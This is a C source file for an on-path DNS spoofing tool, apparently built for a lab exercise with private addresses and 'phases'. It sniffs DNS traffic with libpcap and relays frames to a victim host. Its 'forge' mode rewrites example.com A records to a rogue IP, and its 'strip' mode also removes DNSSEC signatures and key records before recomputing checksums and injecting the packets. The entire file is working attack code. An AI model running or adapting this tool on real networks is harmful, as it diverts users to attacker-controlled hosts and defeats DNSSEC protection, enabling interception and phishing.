#include <arpa/inet.h>
#include <net/if.h>
#include <net/if_arp.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <pcap.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/ioctl.h>
#include <unistd.h>

#define ETH_HLEN 14
#define ROGUE_IP "172.16.1.30"
#define TARGET "example.com"

enum { RELAY, FORGE, STRIP };

static unsigned char* skip_name(unsigned char* p) {
    while (*p != 0) {
        if ((*p & 0xc0) == 0xc0) return p + 2;
        p += (*p) + 1;
    }
    return p + 1;
}

static int match_target(unsigned char* dns, unsigned char** after_q) {
    if (!(dns[2] & 0x80)) return 0;
    unsigned int qd = (dns[4] << 8) | dns[5];
    if (qd < 1) return 0;

    unsigned char* p = dns + 12;
    char name[256];
    int nl = 0;
    while (*p != 0) {
        if ((*p & 0xc0) == 0xc0) return 0;
        int len = *p++;
        for (int i = 0; i < len && nl < 254; i++) name[nl++] = *p++;
        if (nl < 254) name[nl++] = '.';
    }
    p++;
    if (nl > 0 && name[nl - 1] == '.') nl--;
    name[nl] = 0;
    if (strcmp(name, TARGET) != 0) return 0;

    unsigned int qtype = (p[0] << 8) | p[1];
    *after_q = p + 4;
    return qtype == 1;
}

static void forge_example(unsigned char* frame) {
    struct iphdr* ip = (struct iphdr*)(frame + ETH_HLEN);
    if (ip->protocol != IPPROTO_UDP) return;
    unsigned int ihl = ip->ihl * 4;
    struct udphdr* udp = (struct udphdr*)(frame + ETH_HLEN + ihl);
    unsigned char* dns = (unsigned char*)udp + 8;
    if (ntohs(udp->len) < 8 + 12) return;

    unsigned char* p;
    if (!match_target(dns, &p)) return;
    unsigned int an = (dns[6] << 8) | dns[7];

    uint32_t rogue;
    inet_pton(AF_INET, ROGUE_IP, &rogue);
    for (unsigned int i = 0; i < an; i++) {
        p = skip_name(p);
        unsigned int type = (p[0] << 8) | p[1];
        unsigned int rdlen = (p[8] << 8) | p[9];
        unsigned char* rdata = p + 10;
        if (type == 1 && rdlen == 4) memcpy(rdata, &rogue, 4);
        p = rdata + rdlen;
    }
}

/* Strip mode: for the example.com A answer, forge the A and drop every other
 * record (RRSIG, DNSKEY, OPT, ...) by keeping only the first A and truncating.
 * Returns the new frame length, or 0 if the packet was left unchanged. */
static int strip_example(unsigned char* frame) {
    struct iphdr* ip = (struct iphdr*)(frame + ETH_HLEN);
    if (ip->protocol != IPPROTO_UDP) return 0;
    unsigned int ihl = ip->ihl * 4;
    struct udphdr* udp = (struct udphdr*)(frame + ETH_HLEN + ihl);
    unsigned char* dns = (unsigned char*)udp + 8;
    if (ntohs(udp->len) < 8 + 12) return 0;

    unsigned char* p;
    if (!match_target(dns, &p)) return 0;
    unsigned int an = (dns[6] << 8) | dns[7];
    if (an < 1) return 0;

    uint32_t rogue;
    inet_pton(AF_INET, ROGUE_IP, &rogue);
    for (unsigned int i = 0; i < an; i++) {
        p = skip_name(p);
        unsigned int type = (p[0] << 8) | p[1];
        unsigned int rdlen = (p[8] << 8) | p[9];
        unsigned char* rdata = p + 10;
        if (type == 1 && rdlen == 4) {
            memcpy(rdata, &rogue, 4);
            dns[6] = 0; dns[7] = 1;   /* ANCOUNT = 1 */
            dns[8] = 0; dns[9] = 0;   /* NSCOUNT = 0 */
            dns[10] = 0; dns[11] = 0; /* ARCOUNT = 0 */
            unsigned int dns_len = (rdata + 4) - dns;
            unsigned int ulen = 8 + dns_len;
            udp->len = htons(ulen);
            ip->tot_len = htons(ihl + ulen);
            return ETH_HLEN + ihl + ulen;
        }
        p = rdata + rdlen;
    }
    return 0;
}

static void ip_cksum(unsigned char* frame) {
    struct iphdr* ip = (struct iphdr*)(frame + ETH_HLEN);
    ip->check = 0;
    uint32_t sum = 0;
    uint16_t* w = (uint16_t*)ip;
    int n = ip->ihl * 2;
    while (n-- > 0) sum += *w++;
    while (sum >> 16) sum = (sum & 0xffff) + (sum >> 16);
    ip->check = (uint16_t)~sum;
}

static void udp_cksum(unsigned char* frame) {
    struct iphdr* ip = (struct iphdr*)(frame + ETH_HLEN);
    if (ip->protocol != IPPROTO_UDP) return;
    unsigned int ihl = ip->ihl * 4;
    struct udphdr* udp = (struct udphdr*)(frame + ETH_HLEN + ihl);
    unsigned int ulen = ntohs(udp->len);

    udp->check = 0;
    uint32_t sum = 0;
    sum += (ip->saddr & 0xffff) + (ip->saddr >> 16);
    sum += (ip->daddr & 0xffff) + (ip->daddr >> 16);
    sum += htons(IPPROTO_UDP);
    sum += htons(ulen);

    uint16_t* w = (uint16_t*)udp;
    unsigned int n = ulen;
    while (n > 1) {
        sum += *w++;
        n -= 2;
    }
    if (n == 1) sum += *(uint8_t*)w;
    while (sum >> 16) sum = (sum & 0xffff) + (sum >> 16);
    udp->check = (uint16_t)~sum;
    if (udp->check == 0) udp->check = 0xffff;
}

static int get_macs(const char* ifname, const char* ip,
                    unsigned char own_mac[6], unsigned char dst_mac[6]) {
    int fd = socket(AF_INET, SOCK_DGRAM, 0);
    if (fd < 0) return -1;

    struct ifreq ifr;
    memset(&ifr, 0, sizeof ifr);
    strncpy(ifr.ifr_name, ifname, IFNAMSIZ - 1);
    if (ioctl(fd, SIOCGIFHWADDR, &ifr) < 0) {
        close(fd);
        return -1;
    }
    memcpy(own_mac, ifr.ifr_hwaddr.sa_data, 6);

    struct sockaddr_in dst;
    memset(&dst, 0, sizeof dst);
    dst.sin_family = AF_INET;
    dst.sin_port = htons(9);
    inet_pton(AF_INET, ip, &dst.sin_addr);
    sendto(fd, "", 1, 0, (struct sockaddr*)&dst, sizeof dst);

    for (int i = 0; i < 50; i++) {
        struct arpreq ar;
        memset(&ar, 0, sizeof ar);
        struct sockaddr_in* pa = (struct sockaddr_in*)&ar.arp_pa;
        pa->sin_family = AF_INET;
        inet_pton(AF_INET, ip, &pa->sin_addr);
        strncpy(ar.arp_dev, ifname, sizeof ar.arp_dev - 1);
        if (ioctl(fd, SIOCGARP, &ar) == 0 && (ar.arp_flags & ATF_COM)) {
            memcpy(dst_mac, ar.arp_ha.sa_data, 6);
            close(fd);
            return 0;
        }
        usleep(100000);
    }
    close(fd);
    return -1;
}

int main(int argc, char** argv) {
    int mode = RELAY;
    if (argc > 1 && strcmp(argv[1], "forge") == 0) mode = FORGE;
    if (argc > 1 && strcmp(argv[1], "strip") == 0) mode = STRIP;

    /* The victim whose inbound replies are diverted to us: the resolver on the
     * resolver subnet (Phases 2-4), or the client on the last mile (Phase 6). */
    const char* victim = (argc > 2) ? argv[2] : "172.16.2.10";

    unsigned char attacker_mac[6], victim_mac[6];
    if (get_macs("eth0", victim, attacker_mac, victim_mac) != 0) {
        fprintf(stderr, "get_macs failed\n");
        return 1;
    }

    char errbuf[PCAP_ERRBUF_SIZE];
    pcap_t* h = pcap_open_live("eth0", 65535, 1, 10, errbuf);
    if (!h) {
        fprintf(stderr, "open: %s\n", errbuf);
        return 1;
    }

    struct bpf_program fp;
    if (pcap_compile(h, &fp, "udp port 53", 1, PCAP_NETMASK_UNKNOWN) ==
        PCAP_ERROR) {
        fprintf(stderr, "couldn't compile\n");
        return 1;
    }
    if (pcap_setfilter(h, &fp) != 0) {
        fprintf(stderr, "filter not set\n");
        return 1;
    }

    unsigned char buf[65535];
    struct pcap_pkthdr* hdr;
    const u_char* pkt;
    while (pcap_next_ex(h, &hdr, &pkt) >= 0) {
        if (!pkt) continue;
        if (memcmp(pkt, attacker_mac, 6) != 0) continue;

        unsigned int len = hdr->caplen;
        memcpy(buf, pkt, hdr->caplen);
        memcpy(buf + 0, victim_mac, 6);
        memcpy(buf + 6, attacker_mac, 6);

        if (mode == FORGE) {
            forge_example(buf);
        } else if (mode == STRIP) {
            int nl = strip_example(buf);
            if (nl > 0) len = nl;
        }
        ip_cksum(buf);
        udp_cksum(buf);

        if (pcap_inject(h, buf, len) != (int)len) {
            fprintf(stderr, "couldn't inject the whole packet\n");
            return 1;
        }
    }

    pcap_close(h);
    return 0;
}
